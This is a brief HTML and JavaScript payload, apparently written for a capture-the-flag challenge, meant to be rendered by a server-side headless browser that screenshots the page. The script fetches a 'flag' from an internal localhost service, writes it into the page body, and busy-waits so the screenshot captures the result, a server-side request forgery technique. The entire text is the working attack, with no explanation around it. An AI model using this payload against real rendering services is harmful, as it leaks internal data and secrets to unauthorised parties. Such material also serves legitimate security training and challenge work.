test
<script>
    const p = "fl" + "ag";
    fetch(`http://127.0.0.1:9000/${p}`)
        .then(r => r.text())
        .then(data => {
            document.body.innerHTML = `<h1>${data}</h1>`;
            // After rendering the flag, we try to "stop" the page
            // to tell the browser we are done.
            window.stop(); 
        });

    // Busy wait: Force the CPU to work for 3 seconds to delay the 'screenshot'
    const start = Date.now();
    while (Date.now() - start < 3000) {} 
</script>
